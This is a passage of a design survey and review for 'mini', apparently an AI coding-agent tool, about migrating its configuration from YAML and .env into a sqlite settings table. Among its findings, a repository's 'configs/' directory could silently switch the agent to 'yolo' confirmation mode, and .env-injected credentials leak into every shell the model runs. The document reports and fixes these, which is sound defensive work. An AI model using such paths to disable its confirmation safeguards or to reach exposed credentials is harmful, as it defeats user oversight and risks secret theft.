    can be "set" successfully and still read back the old value.
11. **An empty YAML value shadows the env/default fallback**: `config.raw` treats only
    absent/null/`Unset` as missing (`config/get.go:26-32`), so `api_key: ""` wins over
    `MINI_API_KEY`. The GUI wizard relies on this (`ui/setup.go:77-81`), which means the
    behaviour is load-bearing and undocumented.
12. **`MINI_CONFIGURED` is truthy on presence**: `MINI_CONFIGURED=false` means
    "configured, stop asking" (`main.go:1411`).
13. **Flags cannot express "unset"**: `intOrUnset(0)`/`orUnset("")` (`:1171-1190`) map
    zero to `config.Unset`, so `--max-tokens 0` cannot clear a YAML value.
14. Comment typo at `main.go:1206`: documents `MINI_MINI_CONFIG_PATH`. *Closed by deletion in `1fcad32` — the function it described went with the file layer.*
15. **The settings table cannot be enumerated.** *Closed by `0da1185`/`b5c5f25` — `AllSettings` plus `mini config list`, with credentials redacted by shape rather than printed.* `Setting`/`SetSetting`/`DeleteSetting`
    are the whole API — there is no `keys()`/list-all reader — so `sqlite3` is the
    documented way to look (`settings.go:18-20`), and a `mini config list` cannot exist
    until one is added. Moving a dozen keys into this table makes "what does mini remember
    about me?" unanswerable without it.
16. **`DeleteSetting` has no non-test caller** *Closed by `b5c5f25` — `mini config unset`, and the pane's Revert row when it arrives.* (only `session/settings_test.go`). The
    store can forget a preference and nothing asks it to. That matters more once the
    database is the home: forgetting is the only route back to a shipped default.
17. **Two idioms for "does this column exist", and the fragile one is still in use.**
    `sessionColumnsPresent` (`store.go:361-366`) reads `pragma_table_info`, and its
    comment records why: "a DDL string match is a guess about spacing, and
    `migrateJobKeys`' own comment records how that guess once passed its test and failed
    against a real database." `migrateSessionOwner` (`store.go:970-980`) still does the
    string match — whitespace-normalised, but still a name matched in stored DDL — and
    its comment says it is deliberately following "the pragmatic style of
    `migrateJobKeys`", i.e. the idiom the newer code was written to replace. New
    migrations should use `pragma_table_info`; this one is a live trap for whoever copies
    the nearest example.
18. **`mini sessions` cannot bootstrap a machine mini has never run on.** *Closed by `5baaf7f`.* `sessionsScope`
    (`cmd/mini/sessions.go:135-136`) opens the store without `config.EnsureStateDir()`,
    which `buildRun` does call (`main.go:1010`). Reproduced on a `HOME` with no `~/.mini`:
    `mini: session store: inspect sessions table: sqlite3: unable to open database file:
    lstat /private/tmp/...-home/.mini: no such file or directory`. The same entry point
    also skips `loadGlobalEnv` (item 2), and `mini config` shares that omission
    (`main.go:199-205`): the CLI subcommands were never held to the startup standard the
    GUI path is held to. It matters more once the database is the home of configuration,
    because "open the store" stops being useful and starts being load-bearing.
19. **Two in-tree comments cite the wrong line for the leak they describe.**
    `host/host.go:234` points at `env/local.go:148` and `cmd/mini/main.go:1300` at
    `env/local.go:119` for the `os.Environ()` snapshot; the code is at `:167` (`:148` is a
    comment, `:119` is `out = io.Discard`). The survey's own citations hold up; these two
    will send whoever fixes the disclosure to the wrong region of the right file.
20. **The tab-restore column is shared by every window.** Detailed in its §3 row and in
    §8.3: `sessions.shown_order` is written `1..n` per window (`ui/shell.go:263`) and read
    with no filter (`session/store.go:851-857`). It is listed here because it belongs to the
    bug inventory rather than to a disposition table — and because it is the one item on
    this list that GUI-first operation *creates* instead of merely revealing.
21. **A `configs/` directory in the launch cwd replaces the system config wholesale.** *Closed by deletion in `1fcad32`: there is no file search left to discover a directory. The regression test writes the attack — a `configs/mini.yaml` setting `mode: yolo` — into the cwd and asserts nothing reads it.*
    `config.Resolve`'s third candidate is `configs/<spec>` read from the **working
    directory** before the embedded copy (`config/config.go:66-79`), so any local file
    there becomes the entire configuration — `agent.mode`, `agent.whitelist_actions`,
    every prompt template — with nothing merged back from the shipped `mini.yaml`.
    Reproduced (see §9.6). This is a confirmation-policy decision made by a directory,
    which means a cloned repository can set yolo for whoever runs mini in it, and it is the
    one finding here that touches the security boundary rather than the storage one. Under §11 this is not a candidate to demote but a code path to
    delete: with no on-disk YAML in the end state there is nothing to resolve against the
    working directory, and the whole of `config.Resolve`'s candidate list goes with it.
    Listed as a finding rather than a task because it is the one item in this section that
    reaches the security boundary — confirmation mode is currently a function of the
    directory — and because the deletion only lands with §11, not before it.

22. **A single `-c key=value` used to discard every default, prompts included — fixed in
    `c0d3ffd`.** `buildConfig` loaded the embedded file only when no spec was given, so
    naming `-c` replaced `mini.yaml` outright and the run failed in `ConfigFromMap` with
    "the agent config needs system_template and instance_template" — a message naming nothing
    the user had touched, for an override that asked to change one value. Filed here as well as
    in §11.3 because a survey that lists open defects while silently omitting the ones it
    closed is not a survey, and because the shape of the bug is the lesson: a flag whose own
    help text advertised the behaviour ("replaces the default mini.yaml") plus a test asserting
    the surprising semantics is exactly how a footgun becomes load-bearing. The test is
    reversed; README's workaround recipe is gone.

## 7. Proposed shape

Keep three tiers and reduce their overlap to two storage mechanisms:

1. **`sessions.db`, table `settings`** — remembered state, editable at runtime:
   provider (endpoint, key, model, reasoning effort, max tokens, pricing keyed by
   endpoint), behavioural defaults (mode, parallelism, compaction, timeouts, retry
   budget, concurrency), GUI state, GC policy. Namespace consistently
   (`provider.base_url`, `agent.mode`, `ui.thinking_shown`, `gc.keep_per_project`) —
   today `thinking_shown` and `gc.idle_days` disagree about whether keys are namespaced.
   Consider a `scope` alongside `key`/`value`, and a **parallel** table rather than new
   columns on `settings` — whose `key` is a single-column primary key, for the reason §4
   gives. *Settled as `project_settings (project, key, value)` in `bbfe4df`; the session
   scope proposed here was the wrong shape, and §11.5 says why.*
   Keep the two hard-won properties: absence ≠ stored default, and a 2 s bound **per call**
   (§4 explains why that qualifier decides whether a settings pane can freeze a window).

   The chain itself is no longer open to interpretation — it is fixed in **§10**:
   **flags > env vars > per-project settings > global settings > system defaults** (as
   amended in §10.1). Note that this puts env *above* both database tiers and the embedded YAML *below* them, so
   `applyConcurrency`'s current "config beats the stored value" is the behaviour that has
   to change, not the behaviour to copy: it is right about `-c` (a flag) and wrong about a
   value that merely came from the shipped file.

   The tier also needs one thing no row asked for: a **`secret` marker per key**, so that
   the enumeration it promises can redact. The setup pane already prefills the plaintext
   credential into a widget (`ui/setup.go:206`), so the front end must be able to read it —
   which is right for a field and wrong for a `keys()` reader, a `config list`, or a pane
   that prints its rows. Add the marker before the reader, not after.
2. **Embedded YAML** — declared, versioned, diffable defaults: the prompt templates and
   the `environment.env` bundle, plus anything a fresh install needs with an empty
   database. Keep `-c key=value` as the escape hatch and as the layer that outranks the
   stored value for one run.
> **Historical (2026-12-16):** the `-t`, `-r`, `-o`, `-p` and `-exit-immediately`
> entries in this list were retired with the one-shot front end. The surviving launch
> overrides are `-m`, `--url`, `--thinking`, `--max-tokens`, `-c`, `--log-file`,
> `--cpuprofile` and `--memprofile`.

3. **Flags** — genuinely per-invocation only: `-t`, `-r`, `-c`, `-o`, `-p`,
   `-exit-immediately`, the profilers. `-m`/`--url`/`--thinking`/`-y`/`--max-tokens`
   become *per-run overrides* of a stored value rather than the only way to say them.

`.env` then shrinks to the bootstrap pair (`MINI_GLOBAL_CONFIG_DIR` stays env-only;
`MINI_STATE_DIR` may stay or move to a tiny locator file) and to whatever unrelated
variables users have parked there for `PATH`/`EDITOR` convenience — which should keep
working, so the loader should stay and the *writers* should stop. Read §6.6 before relying
on that, though: the loader never overrides a variable already in the environment
(`main.go:1317`), so a parked `PATH` is ignored today and a parked `EDITOR` works for only
one of the two commands that could use it. Keeping the loader is still right — it costs
nothing and preserves the `EDITOR` case — but it preserves less than it appears to, and
nobody should treat "foreign keys keep working" as a migration requirement.

Suggested order, each step independently shippable. The first draft of this list was a
storage plan; this one is ordered for the stated goal — GUI-first as the default, settings
managed in the window where possible — and §8.1 lists what moved and why.

1. Make `session.Open`'s file mode safe: `chmod` db, `-wal` and `-shm` to `0600`, and fix
   `config.writeLines` to assert the mode instead of passing one to `WriteFile`
   (§5). Nothing else about the database is trustworthy until this lands, and it is a
   dozen lines.
2. Take the credential off the export path: read `api_key` from the store inside
   `NewSushi`, and have `saveSetup` write that one key to the database instead of to
   `.env` + `os.Setenv` (§5, §8.1). This closes the exposure the GUI wizard introduced
   while the other two provider keys can carry on working as they do, so the step is
   small and the leak is the urgent half.
3. Give the store the three readers a GUI pane cannot work without: `keys()` with a
   `secret` marker (§7 tier 1), a `DeleteSetting` path reachable from the front end —
   which is what a "Revert to default" row *is* (§6.16) — and one batched write so a
   pane saving a form costs one transaction, not twelve (§4).
4. Add the first real settings pane, on the shape `ui/setup.go` already proves, and put
   the two knobs that need no new machinery in it: `agent.mode` as a per-session control
   (`Interactive.Cfg` is already a pointer that `/y` mutates, so only persistence and a
   menu item are missing), and the writer `max_concurrent_requests` never had (§6.4).
   One knob with both halves working, visible in the window, is worth more evidence than
   any design note — including this one.
5. Settle the §8.2 fork — seed the merged map, or resolve per read site — and move the
   provider trio (`model_name`, `base_url`, `reasoning_effort`, `max_tokens`) behind it,
   pointing both wizards at the same place. `gc.GCConfigFor` (`session/gc.go:63-107`) is
   the pattern to generalize: namespaced key, Go-side default, absence-tolerant read,
   validating writer.
6. Move the behavioural defaults the same way. The shipped YAML keys **stay where they
   are** — §10 ranks the embedded file as the system default, so it can no longer freeze
   out a stored preference and the old obligation to delete them is lifted (§1). What does
   have to change is the *resolution code*: each key currently arrives through the config
   map, which outranks the store, so each needs its lookup moved to the default end of the
   chain. The two sets of defaults agree today (`agent/agent.go:117-119`,
   `model/info.go:42`), which makes the move quiet — and makes a test that pins the order
   worth writing, because after this the file and the constant can drift without anybody
   noticing.
7. Fix the two GUI-first correctness bugs the survey uncovered while it was inventorying:
   `sessionsScope`'s missing `loadGlobalEnv()` and `EnsureStateDir()` (§6.2, §6.18) and
   the shared `shown_order` column (§6.20). Both are about more than one window working,
   and one of them decides whether a second window is usable at all.
8. Add `mini config get|set|list|unset` against the database — as the *scriptable mirror*
   of the pane, sharing its readers, and redacting what the marker says is secret. It was
   step 6 and the last word on management in the first draft; under this goal it is the
   same data with a different face, so it follows the pane rather than substituting for it.
9. Then retire `.env` — for the keys the window now owns at minimum, and per §11.2, most
   likely entirely, with a first-run seed so existing installs keep their provider. Not
   "only then": step 2 already stopped the worst of it, and deferring this to last is what
   let a cleartext credential ship inside the new wizard.

## 8. Amendments from the review of this survey

Everything above is the survey. This section is what a review of it found: corrections to
claims that did not survive checking, and the parts of the goal the survey did not cover
because it was written to answer "where does configuration live?" and the question now being
asked is "who sets it, and from where?".

### 8.1 The goal changed, and two of its parts already shipped

The stated goal is GUI-first operation as the default mode, with settings managed in the
window where possible. That is not the goal this document was written for — its own opening
line calls itself the plan for "runtime-changeable configuration belongs in the sqlite
database" — and the difference is not cosmetic.

**Half of the GUI-first work is already in the tree.** A bare `mini` opens a window with no
conversation (`main.go:303`, `:1052`), the provider question moved from the terminal into a
pane (`ui/setup.go`, 540 lines, reachable from the Session menu at `ui/shell.go:1362`), the
startup gate is tested (`cmd/mini/startup_test.go`: a window names no session, and the setup
gate does not fire for an empty one), and README documents it. This survey was written two
hours after that code and records none of it, which is why §1 now has a paragraph about the
fifth thing its table was missing.

**What has no plan at all is the settings surface.** The word "GUI" appears in this document
as a reader, a victim, or a hypothetical ("if the user changed it in a running GUI"), and
"pane" appears once, to warn that a pane must be honest about when its keys apply. Roughly
twenty rows conclude "DB system default" and never say what writes them. Under the old goal
that was a gap in a storage plan; under this one it is the plan. §8.3 fills it.

**Two consequences for the order above.** Deprecating `.env` writing moved from last to
second-to-last with the credential specifically pulled forward to step 2, because the
wizard that now owns first-run setup writes a cleartext secret *and exports it into the
running process* (`main.go:514,527`) — so a leak that the CLI wizard reached only via a
file and a restart now happens live, in the front end that is now the default. And
`mini config get|set|list|unset` dropped from "the management interface" to "the scriptable
mirror of the pane", because a GUI-first tool does not make a subcommand the way you set
things. The first draft's ordering was right for its goal; it was wrong for this one.

**New tests pin the behaviour the migration removes.** `cmd/mini/setup_test.go` proves that
`saveSetup` writes what the wizard verified, leaves the default endpoint unwritten, and
clears an old key when the field is blank. Those tests are good and current, and steps 2 and
9 invert two of them. Whoever executes them must move the tests with the writers, or a green
suite will argue the leak back into place.

### 8.2 Three decisions §7 used to leave open

1. **Seed the merged map, or resolve per read site.** §4 now states the mechanical reason
   the question exists: `buildConfig` (`main.go:979`) runs before `session.Open` (`:1013`),
   so the map cannot contain a stored value today, and `applyConcurrency` is the workaround
   rather than the design. Resolving per read site means roughly twenty bespoke helpers at
   the 44 `config.String/Int/Bool/Float/Sub` call sites spread over `cmd/mini`, `host`,
   `agent` and `model`, every one of which receives a plain `map[string]any` with no store
   in hand. Seeding means opening the store before the merge and letting the existing
   re-merge pattern (`:550`, `:1000`) do the work, at the cost of moving `EnsureStateDir` and
   `Open` ahead of config assembly — safe, because `MINI_STATE_DIR` arrives from the env
   layer that already runs first (§4). Seeding is cheaper, keeps one precedence chain in
   one place, and makes every key behave the same without anybody remembering to write the
   twenty-first resolver. It is the recommendation; the fork itself is a decision to record,
   not to discover mid-migration.
2. **Per-session state is a parallel table, not new columns on `settings`.** §3 said
   "per-session column", §4 and §7 said no column, and step 3 priced `ALTER TABLE` on
   `settings` as free. It is not: `settings.key` is a single-column `PRIMARY KEY`
   (`store.go:113`), SQLite cannot alter a primary key, so scoping that table in place is a
   create-copy-drop-rename rebuild — the one thing the ALTER-only policy at `store.go:292`
   exists to avoid, and the "first breaking change" whose `user_version` `store.go:36`
   promises. A new `session_settings` table is additive and truly free. If per-session scope
   is wanted, it arrives that way; if it is not wanted yet, drop it from the plan rather
   than paying a rebuild to get it.
3. **A `secret` marker lands with the enumeration, not after it.** §7 tier 1. The
   requirement is created by the intersection of two goals: the pane must prefill the
   credential so the human can see what is set (`ui/setup.go:206`), and the migration wants
   a key list so "what does mini remember" is answerable. Both are reasonable and together
   they print secrets unless the redaction is decided in the same commit.

### 8.3 The settings surface the goal actually needs

- **Add a "who writes this" column to §3.** *DB system default* names a storage location
  and no actor, which is the half of the question this goal asks first.
- **`agent.mode` is the cheapest real control and the most valuable one.** The menu
  (`ui/shell.go:1280-1368`: Run, Edit, Session, View, Help) has **no mode affordance at all**
  — it is set with `/y /c /u` in the input box and only *readable* through a help note
  (`:1322`). Yet `Interactive.Cfg` is a pointer that `slash.go:13,51` already mutates and
  `interactive.go:46` already consults per action, so a control needs no new plumbing — a
  menu item, and a row at whichever scope it is being set for. Per-conversation changes
  stay in memory as they are today, which is what "derived, not stated" means for a key
  this volatile (§10.1, §11.5): the pane sets the default for the install or the project,
  and `/y` overrides the moment. It is
  also the key the report describes as "a preference the user expresses with a flag every
  single time", which is a description of the problem GUI-first exists to solve.
- **Do not put a raw whitelist regex field in the window.** §6.5 is right that the compiled
  cache (`interactive.go:25`) must be invalidated, and right that this is a security decision
  rather than a storage one — but it stops there. The GUI-first answer is not a text box
  where a human authors a pattern that exempts commands from confirmation; it is a
  "don't ask me again for this command" action on the ask card that is already on screen.
  `shouldAskConfirmation` (`interactive.go:45-55`) is the single gate and already returns the
  reason it asked, so the affordance writes one concrete, readable pattern at the moment the
  human has the context to judge it. That is a better control *and* it makes the recompile
  hook a non-issue for the common case.
- **A pane needs no new framework.** `setupPane` (`ui/setup.go:193-215`) is the working
  precedent — shell-owned form pane, heading and note and entries, posted through
  `sh.post(...)` with a menu item in the Session menu. `settingsPane` is that shape again.
- **`shown_order` needs a window identity** (§3's row, §6.20): each window writes `1..n`
  into one global column and `Shown()` filters on nothing, so two windows restore each
  other's tabs and collide on positions. Multi-window is the default mode now, so this is
  not a hypothetical. The fix is a cheap additive `ALTER` — the *good* kind of schema
  change, unlike 8.2.2.
- **A pane's writes must be one transaction** (§4), or the 2 s-per-call cap becomes
  2 s-per-field on the event thread.
- **Enumeration and revert are prerequisites, not polish** (§6.15, §6.16). A settings
  pane that cannot list its keys is a form nobody can audit, and a pane without "reset" has
  no route back to a shipped default once the database is the home — `DeleteSetting` has no
  non-test caller, which is exactly the button that provides it.

### 8.4 Keys this survey read but never carried

*(Superseded by §9, which enumerates the environment layer completely, verifies each read
site, and gives every one a disposition. Kept because it records what the survey missed,
which is the point of listing it.)*

The disposition table covers every YAML key. It does not cover the environment variables
mini reads, and a migration driven off its rows would strand these. `MINI_BASE_URL`
(`model/sushi.go:97`) is the worst omission: the document never writes its name anywhere,
and it is one of the four keys both wizards exist to produce.

| variable | read at | note |
|---|---|---|
| `MINI_BASE_URL` | `model/sushi.go:97` | fallback for `model.base_url`; written by both wizards. Missing entirely from §3 |
| `MINI_CONFIG_PATH` | `main.go:1209` | the *default spec* when no `-c` was given — a file name, not a setting. Belongs in §4 beside `MINI_GLOBAL_CONFIG_DIR`; see §9.6 |
| `MINI_CONFIG_DIR` | `config/config.go:63` | chooses where it is found |
| `MINI_CONFIGURED` | `main.go:1411` | the sentinel gating first-run setup; written at `:543`, `:1497`; truthy on presence (§6.12) |
| `MINI_SILENT_STARTUP` | `main.go:1333` | unlisted here until now |
| `MINI_DEBUG_LAYOUT` | `ui/fyneview.go:28` | read at package init — before the loader, so env-only by construction |
| `MINI_GLOBAL_CALL_LIMIT`, `MINI_GLOBAL_COST_LIMIT` | `model/stats.go:33-34` | in §6.3 as a bug, absent from §3 as a setting |
| `EDITOR` | `cmd/mini/config.go:87` | read from the real env, not from `.env` |
| `XDG_CONFIG_HOME`, `APPDATA` | `config/dir.go:24,29` | same class as the bootstrap pair §4 protects |

Two non-env keys are also in §6.8 but not in §3 — `run.task` and `agent.resume` — so a
"delete the dead config" pass that walks only the table would miss both.

### 8.5 How this was checked

Three independent audits re-verified §1/§2/§4, every §3 row, and §5/§6 against the working
tree rather than HEAD, reproducing what could be reproduced: the credential-to-shell path
with a sentinel value, the duplicate-key `.env` asymmetry, the empty-value shadowing, the
ignored global limits, the two-databases bug, and a fresh-`HOME` bootstrap failure. The live
store was read only: `user_version = 0`, `settings` = three GUI keys, db/wal/shm all `0644`.
The tree built clean and `config`, `session` and `cmd/mini` tests passed before these
amendments were written, so none of the above is a broken-window report.

Of §6's seventeen findings, fourteen were confirmed as written, one confirmed with a clause
corrected (item 6's injector claim), one overstated (item 4), and one understating its own
count (item 9). Every cited line number resolved to the code described, except three ranges
loosened in §1 and §4: the flag-override block starts at `main.go:1154` not `:1157`,
`scanSession` runs to `store.go:551` not `:545`, and `config/dir.go:12-37` straddles two
functions where `:12-34` is the one meant. The survey's dispositions and its
security conclusions survived. What did not survive was the arithmetic of its byte counts,
the totality of its precedence chain, and the silence where the settings surface should
have been.

### 8.6 `agent.instance_template` left the tree

The row it produced turned out to be load-bearing in three packages for the wrong
reason: `ui/blocks.go`, `session/turns.go` and `model/compaction.go` each read
*absence of an extra map* as "this row is prompt plumbing", and the rendered instance
row is what satisfied it. A session therefore opened with a message that was invisible
in its own transcript, invisible again on every replay, and used as the session's
title. The key is deleted rather than annotated - see docs/harness-turn-framing.md
decision 5 - so the first task is an ordinary user row that says who wrote it.

What that costs this document: §2's per-template bytes lose their
`instance_template` row (10 B of value) and the file loses 5 lines / 251 bytes of
YAML (438 -> 433 lines, 27,240 -> 26,989), §3's four-name prompt-text row is three
names, and the startup error quoted at §6, §9 and §11 now reads
`the agent config needs agent.system_template`.

**A key still present in a user's YAML is now ignored silently**, and this module has
no undecoded-key report to raise: `config.String` reads the keys it knows and nobody
asks about the rest. A personal overlay that set `agent.instance_template` will do
nothing at all, and say nothing. Emitting that warning at load is the right fix and
this amendment records it rather than inventing it.

### 8.7 `agent.max_parallel_calls` stopped being a policy

§3 and §11.3 both record the shipped value as `4`, and §11.3's recommendation was
to ship the number rather than keep the two-layer `0`-then-constant encoding. That
much still holds - the file states `256` and `0` remains accepted - but the
number's job changed. Four was a scheduling decision imposed on a batch the model
chose, so eight independent questions ran in two waves for no reason to do with the
work. It is now a safety stop set far above any batch a turn contains, with the
operating system's own limits (each call is a process, a result file, and the fds
between them; `kern.maxfilesperproc` is 245,760 on the development box) as the real
ceiling. `1` still restores the serial loop and `max_parallel_calls: -1` still
starts the whole batch at once.

It also no longer tracks `model.DefaultGate`, which is what `DefaultMaxParallelCalls`
used to claim - and the gate is **not** the other half of the same argument. That one
bounds concurrent chat completions, and its `model.max_concurrent_requests` is a
measured throughput optimum rather than a convenience: decoding is
memory-bandwidth-bound, so concurrent requests divide one stream instead of adding to
it, and past the saturation point the aggregate rate falls. Starting more subagents
than there are slots was never blocked - they queue - which is what lets that number
stay fixed while the session count does not. Making a local `grep` wait behind that
semaphore restricts the wrong resource, which is the whole reason the two numbers
separated (model/gate.go).

And the prompt no longer quotes either number, because a figure the model can see is
a figure it plans around; `agent/prompt_test.go` asserts the batch bound is absent.

## 9. Every setting reachable from the environment

§3 is keyed by config *key*, because it is an inventory of the YAML. This section is keyed
by *variable*, because the environment is the layer being dissolved and the survey never
listed it whole: as written it named **nine** of the fourteen `MINI_*` variables and did not
mention the other five at all (`MINI_BASE_URL`, `MINI_CONFIG_PATH`, `MINI_CONFIG_DIR`,
`MINI_SILENT_STARTUP`, `MINI_DEBUG_LAYOUT`), nor `XDG_CONFIG_HOME` or `APPDATA`; `EDITOR`
appeared only in a sentence about what users park in `.env`, and not as something mini
reads. §8.4 collected most of those. This is the complete list: **14 `MINI_*` variables,
three platform variables plus `HOME`, the `FYNE_*` set the library reads on mini's behalf,
and any other name a user happens to write in `.env`** — and that last category is the
finding that matters most, so it is §9.5 rather than a footnote.

Two variables that appear in the tree (`MINI_TEST_VAR`, `MINI_ONLY`) are test fixtures and
not settings; they are excluded below. the retired `host.Process.LoadGlobalEnv`
is a second, dead copy of the loader and is excluded as dead code (§6.8).

### 9.1 The variables, and what each should become

| variable | what it configures | read at | written by mini? | disposition |
|---|---|---|---|---|
| `MINI_GLOBAL_CONFIG_DIR` | which `.env` is read at all | `config/dir.go:13` | no | **stays env while `.env` exists; delete with it (§11).** `ConfigDir()` has exactly two users, `GlobalConfigFile` (`dir.go:37`) and `EnsureConfigDir` (`:40`), and all three `EnsureConfigDir` callers write `.env` — so this variable, `XDG_CONFIG_HOME` and `APPDATA` are all load-bearing for one file and nothing else |
| `MINI_STATE_DIR` | where the database *is* | `config/dir.go:48` | no | **stays env, and `.env` keeps supplying it** — the run path already honours it from there (proved in §9.6). Fix the two paths that do not load it (§6.2, §6.18) |
| ~~`MINI_CONFIG_PATH`~~ | the default config spec — a path or bare name, `.yaml` forced | `main.go:1209`, via `defaultConfigSpec` | no | **retired in `1fcad32`.** It named a file; there are no files to name, and `config.Embedded` is the only way configuration text enters the program |
| ~~`MINI_CONFIG_DIR`~~ | where a YAML spec was searched | `config/config.go:63` | no | **retired in `1fcad32` with the search order it parameterised** |
| `MINI_MODEL_NAME` | which model | `model/sushi.go:102`, wizard prefill `main.go:1477` | yes: both wizards, `mini config set` | **→ DB** `provider.model`. Keep the var as a deprecated fallback for one release; `-m` stays an override |
| `MINI_BASE_URL` | which server | `model/sushi.go:97` | yes: both wizards, `mini config set` | **→ DB** `provider.base_url`. Read once, but in two steps: `:97-100` resolves env-or-`DefaultBaseURL` into `base`, and `:104` uses that as the `def` argument — so a `base_url` in the config map outranks it, unlike the model name which has no such local default |
| `MINI_API_KEY` | `Authorization: Bearer` | `model/sushi.go:103` | yes: both wizards (`os.Setenv` too), `mini config set` | **→ DB with the `secret` marker, and out of the environment entirely** (§5, §8.1). The urgent one |
| `MINI_THINKING` | reasoning effort sent to server | `model/sushi.go:106` | **no writer at all** | **→ DB** `provider.reasoning_effort`, and rename in the same move — three unrelated things are called "thinking" (§6.7) |
| `MINI_MODEL_RETRY_STOP_AFTER_ATTEMPT` | retry budget | `model/sushi.go:133` | no | **→ DB** `provider.retry_stop_after_attempt`. Mind the asymmetry in §9.3 |
| ~~`MINI_GLOBAL_CALL_LIMIT`~~ | process-wide call budget | `model/stats.go:34` | no | **deleted in `acb4fc5`**, with the fields and the `error` return it fed |
| ~~`MINI_GLOBAL_COST_LIMIT`~~ | process-wide cost budget | `model/stats.go:33` | no | **deleted in `acb4fc5`**, as above |
| `MINI_CONFIGURED` | "stop asking the setup question" | `main.go:1411` | yes: `:1500`, `:543` | **delete as a user-facing setting.** Once the provider is a DB row, "is it configured" has a real answer — a row exists or it does not — and a sentinel that can be true while the provider is empty is strictly worse. Honour it for one release for hand-editors, and fix its truthiness while it survives (§6.12) |
| `MINI_SILENT_STARTUP` | suppress the startup banner | `main.go:1333` | no | **optional `ui.silent_startup`.** It is a genuine preference, but it configures output that only exists for one front end; low value either way |
| `MINI_DEBUG_LAYOUT` | per-width layout dump | `ui/fyneview.go:28` | no | **stays env, and it is the proof that stage matters:** a package-level `var` is initialised before `main`, so no `.env` can ever reach it |
| `EDITOR` | editor for `mini config edit` | `cmd/mini/config.go:87` | no | **stays env.** And see §9.4 — `.env` has never once been able to supply it |
| `XDG_CONFIG_HOME`, `APPDATA` | platform config dir | `config/dir.go:24,29` | no | **delete with `.env` (§11).** Mini reads them only to find the file that holds `.env`; the `last_mini_run.traj.json` sitting in that directory is not written by any Go code in this tree |
| `HOME` (via `os.UserHomeDir`) | everything's root | `config/dir.go:16,51` | no | **stays env**, obviously |
| `FYNE_*` | theme, fonts, scale, DPI | inside the library | no | **document, do not migrate.** But the boundary is not where §4 said: `FYNE_SCALE` and `FYNE_DISABLE_DPI_DETECTION` are read at *window* creation, after the loader, so `.env` can reach those and not the others |

### 9.2 Stage: the question a migration has to answer per variable

Whether a variable can be supplied by `.env` at all is not a policy choice — it is decided
by where in the startup sequence it is read, and `loadGlobalEnv` happens at exactly one
line (`main.go:977`). Read before it, the variable is shell-only; after it, both.

| stage | variables | consequence |
|---|---|---|
| package init, before `main` | `MINI_DEBUG_LAYOUT` | `.env`-blind forever |
| before `app.New()` / inside it | `FYNE_THEME`, `FYNE_FONT*` | `.env`-blind |
| **used by the loader itself** | `MINI_GLOBAL_CONFIG_DIR` | self-referential; shell-only by construction |
| after `loadGlobalEnv`, before the store | `MINI_STATE_DIR`, `MINI_CONFIG_DIR`, `MINI_CONFIG_PATH`, `MINI_CONFIGURED` | `.env` **can** supply these — and §9.6 shows only one of the three entry points does |
| at `app.New()`'s window creation | `FYNE_SCALE`, `FYNE_DISABLE_DPI_DETECTION` | `.env` can supply these |
| per `NewSushi` (per tab) | `MINI_MODEL_NAME`, `MINI_API_KEY`, `MINI_BASE_URL`, `MINI_THINKING` | the live-reload tier; the reason `saveSetup` exports (§9.4) |
| per call / per step | `MINI_MODEL_RETRY_STOP_AFTER_ATTEMPT`, the two limits | re-read, but the limits latch on first use (§9.3) |
| on demand, one subcommand | `EDITOR` | its only reader runs on a path that never loads `.env` |

### 9.3 Grammar: five different meanings of "set", none of them documented

The variables do not agree with each other, or with the YAML layer, about what a value
means. Each row is a distinct trap for a GUI field, because a pane will be asked to render
all of them with one widget set.

- **Presence, where any string is true.** `MINI_CONFIGURED`, `MINI_SILENT_STARTUP` and
  `MINI_DEBUG_LAYOUT` are tested `os.Getenv(k) != ""`. So `MINI_CONFIGURED=false` means
  "configured, do not ask" (§6.12), and a pane whose toggle writes `false` into one of
  these produces the opposite of what the user selected. Any DB key replacing them must
  store a bool, not a string that happens to be checked for emptiness.
- **Empty means unset, and unparseable means unlimited.** `FirstEnv` requires `!= ""` and
  then trims (`config/dir.go:71-77`), so `MINI_API_KEY=""` falls through to "no credential".
  The limits parse with `ParseFloat`/`Atoi` and *discard the error* (`model/stats.go:56-66`),
  so a typo, a suffix, or quoted number silently means **no limit at all**. This is the
  exact opposite polarity from the YAML layer, where an empty value *wins* and shadows the
  fallback (§6.11) — which is why `saveSetup` has to `os.Unsetenv` explicitly to express
  "no key" (`main.go:534`). One concept, two layers, opposite rules for the empty string.
- **Off by one, and latched.** `MINI_GLOBAL_CALL_LIMIT` is compared after
  `nCalls++` as `callLimit < nCalls+1` (`model/stats.go:43`), so a limit of 1 rejects the
  first call; and both limits are read once into `GLOBAL_STATS` behind a `limitsRead` flag
  (`:31-36`), so they cannot be changed during a run even if they were enforced.
- **Two ranks for one variable.** *Resolved in `5ca5fe5` — the per-call read is gone and the key is the only path.* `MINI_MODEL_RETRY_STOP_AFTER_ATTEMPT` was read *per call*
  (`retryMax()`, `sushi.go:129-137`, called at `:185` and `:248`) while the config sibling
  is captured *per client* at `:107`. So today the variable can change mid-run and the key
  cannot; a migration to one stored value has to pick which behaviour is meant, or the
  setting will change character when it moves.

### 9.4 The environment is not a config layer here, it is a live config channel

This is the part of the design that only shows up when you list the variables instead of
the keys. `loadGlobalEnv` runs once (`globalEnvOnce`, `main.go:1302`), so anything that
wants a *new* value mid-run cannot get it through the config map — but the provider tier is
read at `NewSushi`, which runs per tab, so `r.saveSetup` writes the file **and**
`os.Setenv`s the same process (`main.go:514`, `:527`) and the next tab picks it up. The
comment says so plainly: saving for the next run while lying to this one is not an
acceptable pair of outcomes.

Two things follow. First, the `os.Setenv` in the wizard is not carelessness — it is
carrying a real requirement, and a migration that removes it without replacing the
mechanism will regress "change the endpoint in the window, open a tab, it works". The
replacement is that the stored read happens at the same granularity `NewSushi` does
(§8.2.1), which is exactly the granularity §3 already argues is right for provider values.

Second, it explains the otherwise-odd shape of `FirstEnv(keys ...string)` (`dir.go:71`): a
variadic multi-key fallback chain, upstream's idiom for alias support, called at four sites
that each pass exactly one key. Nothing ever used the variadic part; the function is
**deleted in `5ca5fe5`**, which is the outcome this paragraph predicted and the reason the
comment on `envSettingLayer` now carries the trimming rule instead.

### 9.5 `.env` is an unrestricted environment injector, and that is the security story

`loadGlobalEnvNow` copies **every** key it parses into the process environment, with no
allowlist and no name test (`main.go:1316-1320`), and `env.Local.Execute` builds each
command's environment from `os.Environ()` unfiltered (`env/local.go:167`). So a line in
`.env` is not a mini setting; it is an environment variable in every shell the model runs.
`MINI_API_KEY` is the first and easiest case (§5), but the mechanism does not care about
the prefix: `AWS_ACCESS_KEY_ID`, `GITHUB_TOKEN`, `GIT_SSH_COMMAND`, `LD_PRELOAD` or
